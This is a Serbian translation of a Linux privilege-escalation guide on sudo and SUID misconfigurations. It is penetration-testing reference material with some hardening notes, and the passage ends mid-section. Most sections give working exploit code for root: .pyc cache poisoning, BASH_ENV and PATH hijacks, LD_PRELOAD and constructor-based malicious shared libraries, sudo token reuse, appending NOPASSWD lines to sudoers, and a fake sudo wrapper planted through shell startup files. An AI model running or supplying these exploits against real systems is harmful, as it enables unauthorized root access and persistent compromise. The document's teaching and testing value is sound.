### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Trovanje upisa u `__pycache__` / `.pyc` za uvoze Python-a dozvoljene putem sudo-a

Ako **Python skripta dozvoljena putem sudo-a** uvozi modul čiji direktorijum paketa sadrži **upisiv `__pycache__`**, možda možete da zamenite keširani `.pyc` i izvršite kod kao privilegovani korisnik pri sledećem uvozu.<sup>[[30]](#references)</sup>

- Zašto ovo funkcioniše:
  - CPython čuva keš bajtkoda u `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>
  - Interpreter proverava **zaglavlje** (magijski broj i metapodatke vremenske oznake/heša povezane sa izvornim kodom), a zatim izvršava marshaled kodni objekat sačuvan iza tog zaglavlja.
  - Ako možete da **obrišete i ponovo napravite** keširanu datoteku zato što je direktorijum upisiv, i dalje možete da zamenite datoteku `.pyc` koja je u vlasništvu root-a, ali nije upisiva.
- Uobičajen scenario:
  - `sudo -l` prikazuje Python skriptu ili omotač koji možete da pokrenete kao root.
  - Ta skripta uvozi lokalni modul iz `/opt/app/`, `/usr/local/lib/...` itd.
  - Direktorijum `__pycache__` uvezenog modula upisiv je za vašeg korisnika ili za sve korisnike.

Brza provera:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Ako možete da pregledate privilegovanu skriptu, utvrdite koji se moduli uvoze i gde se nalazi njihova keš fascikla:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Postupak zloupotrebe:

1. Pokrenite skriptu dozvoljenu putem sudo-a jednom kako bi Python napravio ispravnu keširanu datoteku, ako ona već ne postoji.
2. Pročitajte prvih 16 bajtova iz ispravne datoteke `.pyc` i ponovo ih upotrebite u zatrovanoj datoteci.
3. Kompajlirajte objekat koda sa korisnim sadržajem, pretvorite ga u bajtove pomoću `marshal.dumps(...)`, obrišite izvornu keširanu datoteku i ponovo je napravite koristeći originalno zaglavlje i svoj zlonamerni bajtkod.
4. Поново покрените скрипту за коју је дозвољен sudo да би увоз извршио ваш корисни терет као root.

Важне напомене:

- Поновна употреба оригиналног заглавља је кључна јер Python проверава метаподатке кеша у односу на изворну датотеку, а не то да ли се тело бајткода заиста подудара са извором.
- Ово је нарочито корисно када је изворна датотека у власништву root-а и није уписива, али је директоријум `__pycache__` који је садржи уписив.
- `PYTHONDONTWRITEBYTECODE=1` и `python -B` спречавају Python да уписује нове датотеке `.pyc`; они **не** спречавају учитавање већ постојећег важећег кеша који је нападач заменио. Кључно питање је да ли корисник са нижим привилегијама може да замени кеш који ће привилеговани увоз прихватити. Пре учитавања кешираног бајткода, Python проверава метаподатке временске ознаке/величине или хеша. Погледајте [референтну документацију за Python увоз](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) и [документацију командне линије](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Минимални облик доказа концепта:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Уверите се да ниједан директоријум у путањи за увоз Python-а коју користи привилеговани процес није уписив за кориснике са нижим привилегијама, укључујући `__pycache__`.
- Проверите власништво и дозволе директоријума кеша, укључујући постојеће датотеке `.pyc`. Онемогућавање уписивања бајткода може смањити стварање нових кеш датотека, али не чини безопасним постојећи кеш који се може заменити.
- Са локалним Python модулима и директоријумима кеша који су уписиви поступајте исто као са уписивим shell скриптама или дељеним библиотекама које извршава root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV сачуван преко sudo env_keep → root shell

Ако sudoers чува `BASH_ENV` (нпр. `Defaults env_keep+="ENV BASH_ENV"`), можете искористити Bash-ово понашање при покретању неинтерактивних процеса да бисте извршили произвољан код као root приликом покретања дозвољене команде.<sup>[[24]](#references)</sup>

- Зашто ово функционише: У неинтерактивним процесима љуске Bash чита `$BASH_ENV` и учитава ту датотеку пре покретања циљне скрипте. Многа sudo правила дозвољавају покретање скрипте или омотача љуске. Ако sudo сачува `BASH_ENV`, ваша датотека се учитава са root привилегијама.<sup>[[23]](#references)</sup>

- Requirements:
  - Sudo правило које можете да покренете (било која мета која неинтерактивно позива `/bin/bash` или било која bash скрипта).
  - `BASH_ENV` је присутан у `env_keep` (проверите помоћу `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Уклоните `BASH_ENV` (и `ENV`) из `env_keep`; предност дајте опцији `env_reset`.
  - Избегавајте омотаче љуске за команде дозвољене преко sudo-а; користите минималне бинарне датотеке.
  - Размотрите евидентирање sudo I/O-а и упозоравање када се користе сачуване променљиве окружења.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform преко sudo-а са сачуваним HOME (!env_reset)

Када sudo дозвољава покретање Terraform-а као корисника са већим привилегијама, `!env_reset` је показатељ да треба проверити које променљиве окружења заиста остају сачуване по том конкретном правилу. Проверите ефективну вредност `HOME` или `TF_CLI_CONFIG_FILE` пре него што конфигурацију `.terraformrc` или `terraform.rc` уписиву за позиваоца сматрате активном CLI конфигурацијом. Ставка `provider_installation.dev_overrides` је релевантна само ако фиксна Terraform команда учитава тог добављача и ако позивалац може да постави његову извршну датотеку у изабрани директоријум.<sup>[[25]](#references)</sup>

- Usmerite potrebnog provajdera na direktorijum u koji može da upisuje i postavite zlonamerni dodatak nazvan po provajderu (npr., `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform neće uspeti da obavi Go rukovanje sa dodatkom, ali će pre prekida izvršiti sadržaj kao root, ostavljajući za sobom SUID ljusku.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Zaobilaženje provera TF_VAR nadjačavanjem i simboličkih veza

Terraform promenljive mogu se zadati putem `TF_VAR_<name>` promenljivih okruženja ako ih konkretno sudo pravilo čuva. Za **čitanje** preko simboličke veze ka izvoru potreban je i provajder koji prati vezu i kopira zaštićeni sadržaj na odredište koje pozivalac može da čita. Za **upis** preko simboličke veze ka odredištu zasebno je potreban unos odredišta koji kontroliše pozivalac i privilegovani provajder koji prati vezu pri upisu; naknadni zakazani posao samo je jedna od mogućih posledica. Pre testiranja bilo kog od ova dva načina, pregledajte tačno sudo odobrenje, relevantne `.tf` datoteke, izabranu konfiguraciju CLI-ja i vlasništvo nad putanjama pomoću komandi samo za čitanje, kao što su `sudo -l`, `stat` i `readlink`. Slabe leksičke provere kao što je `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` ne razrešavaju simboličke veze:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform razrešava simboličku vezu i kopira stvarni `/root/root.txt` na odredište koje napadač može da čita. Isti pristup može da se iskoristi za **upis** u privilegovane putanje tako što se unapred kreiraju simboličke veze ka odredištu (npr. usmeravanjem odredišne putanje provajdera unutar `/etc/cron.d/`).

### <span class="translation-source-anchor" id="requiretty--requiretty"></span>zahteva TTY / !zahteva TTY

U nekim starijim distribucijama sudo može biti konfigurisan sa opcijom `requiretty`, koja primorava sudo da se pokreće samo iz interaktivnog TTY-ja. Ako je podešeno `!requiretty` (ili opcija nije navedena), sudo može da se izvrši iz neinteraktivnih konteksta, kao što su obrnute ljuske, cron poslovi ili skripte.

```bash
Defaults !requiretty
```

Ovo samo po sebi nije direktna ranjivost, ali proširuje skup situacija u kojima se sudo pravila mogu zloupotrebiti bez potrebe za punim PTY-jem.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / nebezbedni secure_path → otmica PATH-a

Ako `sudo -l` prikazuje `env_keep+=PATH` ili `secure_path` koji sadrži unose u koje napadač može da upisuje (npr., `/home/<user>/bin`), nepotpuno navedena spoljna komanda unutar cilja dozvoljenog preko sudo može biti zamenjena.<sup>[[3]](#references)</sup> Vredi proveriti i odsustvo efektivnog `secure_path` **ako** sudo okruženje komande čuva promenljivu `PATH` koju kontroliše pozivalac; samo odsustvo ne dokazuje da je to slučaj. Pročitajte dozvoljenu skriptu bez pokretanja, a zatim proverite tačno RunAs pravilo i pravilo za argumente, efektivnu putanju za pretragu komandi i prethodni direktorijum koji je moguće menjati i kroz koji je moguće prolaziti, a koji sadrži ime komande. Autentifikacija, `NOEXEC`, ugrađene komande ljuske i apsolutne putanje komandi mogu da promene ishod.

- Uslovi: sudo pravilo (često `NOPASSWD`) koje pokreće skriptu/binarnu datoteku koja poziva komande bez apsolutnih putanja (`free`, `df`, `ps` itd.) i unos u PATH u koji može da se upisuje, a koji se prvi pretražuje.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Izvršavanje preko sudo-a uz zaobilaženje putanja
**Pređite** na čitanje drugih datoteka ili koristite **simboličke veze**. Na primer, u datoteci sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Ako se koristi **džoker** (\*), sve je još jednostavnije:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Protivmere**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Sudo komanda/binarnа datoteka sa SUID oznakom bez putanje do komande

Ako je **sudo dozvola** dodeljena jednoj komandi **bez navođenja putanje**: _hacker10 ALL= (root) less_ , možete to iskoristiti promenom promenljive PATH

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Ova tehnika se može koristiti i ako **suid** binarna datoteka **izvršava drugu komandu bez navođenja putanje do nje (uvek proverite pomoću** _**strings**_ **sadržaj neobične SUID binarne datoteke)**.

[Primeri korisnog tereta za izvršavanje.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>SUID binarna datoteka sa putanjom do komande

Ako **suid** binarna datoteka **izvršava drugu komandu navodeći njenu putanju**, možete pokušati da **izvezete funkciju** čiji je naziv isti kao naziv komande koju poziva suid datoteka.

Na primer, ako suid binarna datoteka poziva _**/usr/sbin/service apache2 start**_ , pokušajte da napravite funkciju i izvezete je:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Zatim, kada pozovete suid binarnu datoteku, izvršiće se ova funkcija

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Prilagođeni SUID omotači za kopiranje

SUID pomoćni program u vlasništvu root korisnika koji prihvata putanje izvora i odredišta može preći dve različite granice poverenja. Ako sastavlja komandu ljuske iz bilo kog od argumenata (na primer, prosleđujući konstruisanu komandu `cp` funkciji `system()`), metaznakovi ljuske mogu izvršiti drugu komandu sa efektivnim privilegijama programa. Čak i ako bezbedno poziva `cp` bez ljuske, neograničeno odredište može omogućiti proizvoljan privilegovani upis u datoteke kao što je `/etc/passwd`. Pregledajte obradu argumenata omotača, ponašanje efektivnog UID-a, ograničenja odredišta i da li kopirana datoteka zadržava sadržaj koji kontroliše pozivalac; generička greška komande `cp` ili sam SUID bit ne dokazuju nijedan od ova dva slučaja. Pasivno popišite binarnu datoteku i dozvole pre bilo kakvog ručnog testiranja.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Skripta sa dozvolom za upis koju izvršava SUID omotač

Česta pogrešna konfiguracija prilagođenih aplikacija jeste SUID omotač u vlasništvu root korisnika koji izvršava skriptu, dok u samu skriptu mogu da upisuju korisnici sa niskim privilegijama.

Tipičan obrazac:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Ako u `/usr/local/bin/backup.sh` može da se upisuje, možete dodati komande korisnog tereta, a zatim izvršiti SUID omotač:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Brze provere:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Ovaj način napada naročito je čest kod omotača za „održavanje“/„rezervne kopije“ koji se isporučuju u direktorijumu `/usr/local/bin`.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD i **LD_LIBRARY_PATH**

Promenljiva okruženja **LD_PRELOAD** koristi se za navođenje jedne ili više deljenih biblioteka (datoteka .so) koje će učitavač učitati pre svih ostalih, uključujući standardnu C biblioteku (`libc.so`). Ovaj postupak je poznat kao prethodno učitavanje biblioteke.

Međutim, radi očuvanja bezbednosti sistema i sprečavanja zloupotrebe ove mogućnosti, naročito kod **suid/sgid** izvršnih datoteka, sistem primenjuje određene uslove:

- Učitavač zanemaruje **LD_PRELOAD** za izvršne datoteke kod kojih se stvarni ID korisnika (_ruid_) ne podudara sa efektivnim ID-om korisnika (_euid_).
- Kod izvršnih datoteka sa suid/sgid dozvolama prethodno se učitavaju samo biblioteke iz standardnih putanja koje i same imaju suid/sgid dozvole.

До ескалације привилегија може доћи ако можете да извршавате команде помоћу `sudo` и ако излаз команде `sudo -l` садржи ставку **env_keep+=LD_PRELOAD**. Ова конфигурација омогућава да се променљива окружења **LD_PRELOAD** задржи и препозна чак и када се команде покрећу помоћу `sudo`, што потенцијално омогућава извршавање произвољног кода са повишеним привилегијама.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Сачувајте као **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Затим га **компајлирајте** помоћу:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

На крају, **ескалирајте привилегије** покретањем

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Сличан напад за ескалацију привилегија може се извести ако нападач контролише променљиву окружења **LD_LIBRARY_PATH** , јер тако контролише путању на којој ће се тражити библиотеке.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID бинарна датотека – убризгавање .so датотеке

Када наиђете на бинарну датотеку са дозволама **SUID** која делује необично, добра је пракса да проверите да ли исправно учитава датотеке **.so** . То можете проверити покретањем следеће команде:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

На пример, грешка попут _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (Нема такве датотеке или директоријума)"_ указује на могућност експлоатације.

Да бисте ово искористили, направите C датотеку, на пример _"/path/to/.config/libcalc.c"_, која садржи следећи код:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Када се компајлира и покрене, овај код настоји да повиси привилегије изменом дозвола датотека и покретањем љуске са повишеним привилегијама.

Компајлирајте горњу C датотеку у датотеку дељеног објекта (.so) помоћу:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

На крају, покретање угрожене SUID бинарне датотеке требало би да активира експлоатацију и потенцијално доведе до компромитовања система.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Отмица дељеног објекта

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Сада када смо пронашли SUID бинарну датотеку која учитава библиотеку из фасцикле у коју можемо да уписујемо, направимо библиотеку у тој фасцикли под потребним именом:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Ако добијете грешку као што је

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

то значи да генерисана библиотека мора да садржи функцију под називом `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) је одабрана листа Unix бинарних датотека које нападач може да искористи за заобилажење локалних безбедносних ограничења. [**GTFOArgs**](https://gtfoargs.github.io/) је исто, али за случајеве када можете да **убаците само аргументе** у команду.

Пројекат прикупља легитимне функције Unix бинарних датотека које се могу злоупотребити за излазак из ограничених љуски, ескалацију или одржавање повишених привилегија, пренос датотека, покретање везујућих и обрнутих љуски и обављање других задатака након експлоатације.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Ако можете да приступите команди `sudo -l`, можете да користите алатку [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) да проверите да ли може да пронађе начин за експлоатацију неког sudo правила.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Поновна употреба sudo токена

Ако имате **приступ команди sudo** , али не и лозинку, можете да ескалирате привилегије тако што ћете **сачекати да се изврши sudo команда, а затим отети токен сесије**.<sup>[[18]](#references)</sup>

Uslovi za eskalaciju privilegija:

- Već imate shell kao korisnik „_sampleuser_“
- „_sampleuser_“ je **koristio `sudo`** za izvršavanje nečega u **poslednjih 15 minuta** (podrazumevano, to je trajanje sudo tokena koji nam omogućava da koristimo `sudo` bez unošenja lozinke)
- vrednost `cat /proc/sys/kernel/yama/ptrace_scope` je 0
- `gdb` je dostupan (možete da ga otpremite)

(Možete privremeno da omogućite `ptrace_scope` komandom `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` ili trajno tako što ćete izmeniti `/etc/sysctl.d/10-ptrace.conf` i postaviti `kernel.yama.ptrace_scope = 0`)

Ako su svi ovi uslovi ispunjeni, **možete eskalirati privilegije pomoću:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **Prvi exploit** (`exploit.sh`) će napraviti binarnu datoteku `activate_sudo_token` u direktorijumu _/tmp_. Možete je upotrebiti da **aktivirate sudo token u svojoj sesiji** (nećete automatski dobiti root shell; izvršite `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **Drugi exploit** (`exploit_v2.sh`) će napraviti sh shell u direktorijumu _/tmp_ , **u vlasništvu root-a i sa setuid bitom**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **Treći exploit** (`exploit_v3.sh`) će **napraviti sudoers datoteku** koja omogućava da **sudo tokeni nikada ne isteknu i da svi korisnici mogu da koriste sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<KorisničkoIme>

Ako imate **dozvolu za pisanje** u fascikli ili u nekoj od datoteka napravljenih u njoj, možete da upotrebite binarnu datoteku [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) da biste **napravili sudo token za korisnika i PID**.\
Na primer, ako možete da prepišete datoteku _/var/run/sudo/ts/sampleuser_ i imate shell tog korisnika sa PID-om 1234, možete da **dobijete sudo privilegije** bez poznavanja lozinke, tako što ćete izvršiti:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Datoteka `/etc/sudoers` i datoteke u direktorijumu `/etc/sudoers.d` određuju ko može da koristi `sudo` i na koji način. Ove datoteke **podrazumevano mogu da čitaju samo korisnik root i grupa root**.\
**Ako** možete da **čitate** ovu datoteku, možda ćete moći da **dođete do zanimljivih informacija**, a ako možete da **pišete** u neku datoteku, moći ćete da **eskalirate privilegije**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Ako možete da pišete, možete zloupotrebiti ovu dozvolu

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Još jedan način za zloupotrebu ovih dozvola:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Postoje alternative binarnoj datoteci `sudo`, kao što je `doas` za OpenBSD; ne zaboravite da proverite njenu konfiguraciju u datoteci `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Ako `doas` dozvoljava upotrebu uređivača ili interpretera, proverite načine zaobilaženja u stilu GTFOBins:

```bash
doas vim
:!/bin/sh
```

Pravilo `doas` koje omogućava rad kao root za originalni Python-bazirani `dstat` takođe je razlog da proverite putanju do dodataka. U njegovom [priručniku](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) i [izvornom kodu](https://github.com/dstat-real/dstat/blob/master/dstat) navedeni su `/usr/share/dstat/` i `/usr/local/share/dstat/` kao lokacije za dodatke `dstat_*.py`. Ako trenutni korisnik može da piše u lokaciju koju instalirana verzija zaista koristi i da je pretražuje, izabrani dodatak može da se pokrene s RunAs identitetom `doas`. Proverite efektivno pravilo, lokaciju dodataka u toj verziji, dozvole za direktorijume i njihove nadređene direktorijume ili ACL-ove, kao i to da li pozivalac može da izabere dodatak; samo pravilo `dstat` ili direktorijum u koji može da se upisuje predstavljaju tek naznaku. Druge implementacije programa `dstat` mogu da koriste drugačije sisteme dodataka. Pregledajte metapodatke pasivno, bez učitavanja dodatka.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Preotimanje sudo-a

Ako znate da se **korisnik obično povezuje sa mašinom i koristi `sudo`** za eskalaciju privilegija, a dobili ste ljusku u kontekstu tog korisnika, možete **da napravite novu izvršnu datoteku sudo** koja će izvršiti vaš kod kao root, a zatim i korisnikovu komandu. Zatim **izmenite $PATH** korisničkog konteksta (na primer, dodavanjem nove putanje u .bash_profile), tako da se pri pokretanju komande sudo pokrene vaša izvršna datoteka sudo.

Imajte na umu da ćete, ako korisnik koristi drugu ljusku (ne bash), morati da izmenite druge datoteke da biste dodali novu putanju. Na primer, [sudo-piggyback](https://github.com/APTy/sudo-piggyback) menja `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Još jedan primer možete pronaći u [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Ili pokrenuti nešto poput:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Deljena biblioteka

### ld.so

Datoteka `/etc/ld.so.conf` pokazuje **odakle potiču učitane konfiguracione datoteke**. Ova datoteka obično sadrži sledeću putanju: `include /etc/ld.so.conf.d/*.conf`

To znači da će biti pročitane konfiguracione datoteke iz direktorijuma `/etc/ld.so.conf.d/*.conf`. Ova konfiguraciona datoteka **ukazuje na druge fascikle** u kojima će se **biblioteke** **tražiti** . Na primer, sadržaj datoteke `/etc/ld.so.conf.d/libc.conf` je `/usr/local/lib`. **To znači da će sistem tražiti biblioteke u direktorijumu `/usr/local/lib`**.

Ako iz nekog razloga **korisnik ima dozvole za upisivanje** u bilo koju od navedenih putanja: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, u bilo koju datoteku unutar `/etc/ld.so.conf.d/` ili u bilo koji direktorijum naveden u konfiguracionoj datoteci unutar `/etc/ld.so.conf.d/*.conf`, možda će moći da eskalira privilegije.\
Na sledećoj stranici pogledajte **kako da iskoristite ovu pogrešnu konfiguraciju** :


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Kopiranjem biblioteke u `/var/tmp/flag15/`, program će je koristiti sa te lokacije, kako je navedeno u promenljivoj `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Zatim napravite zlonamernu biblioteku u `/var/tmp` pomoću `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Mogućnosti

Mogućnosti sistema Linux dodeljuju procesu **podskup dostupnih root privilegija**. Ово ефективно разлаже root **привилегије на мање, засебне целине**. Свака од ових целина може засебно да се додели процесима. Тако се смањује укупан скуп привилегија, чиме се умањује ризик од злоупотребе.\
Прочитајте следећу страницу да бисте **сазнали више о могућностима и начинима њихове злоупотребе**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Дозволе директоријума

У директоријуму, **бит „извршавање“** значи да погођени корисник може да „**cd**“-ује у фасциклу.\
Бит **„читање“** значи да корисник може да **излиста** **датотеке**, а бит **„писање“** значи да корисник може да **обрише** и **направи** нове **датотеке**.

## <span class="translation-source-anchor" id="acls"></span>ACL-ови

Листе контроле приступа (ACL-ови) представљају секундарни слој дискреционих дозвола, који може да **надјача традиционалне дозволе ugo/rwx**. Ове дозволе пружају већу контролу над приступом датотекама или директоријумима, омогућавајући доделу или ускраћивање права одређеним корисницима који нису власници нити су део групе. Овај ниво **детаљности омогућава прецизније управљање приступом**. Више детаља можете пронаћи [**овде**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Доделите** кориснику „kali“ дозволе за читање и писање над датотеком:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Пронађите** датотеке са одређеним ACL-овима на систему:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Скривена ACL задња врата у sudoers додатним датотекама

Честа погрешна конфигурација је датотека у власништву root-а у директоријуму `/etc/sudoers.d/` са режимом `440`, која и даље ACL-ом даје дозволу писања кориснику са ниским привилегијама.

```bash
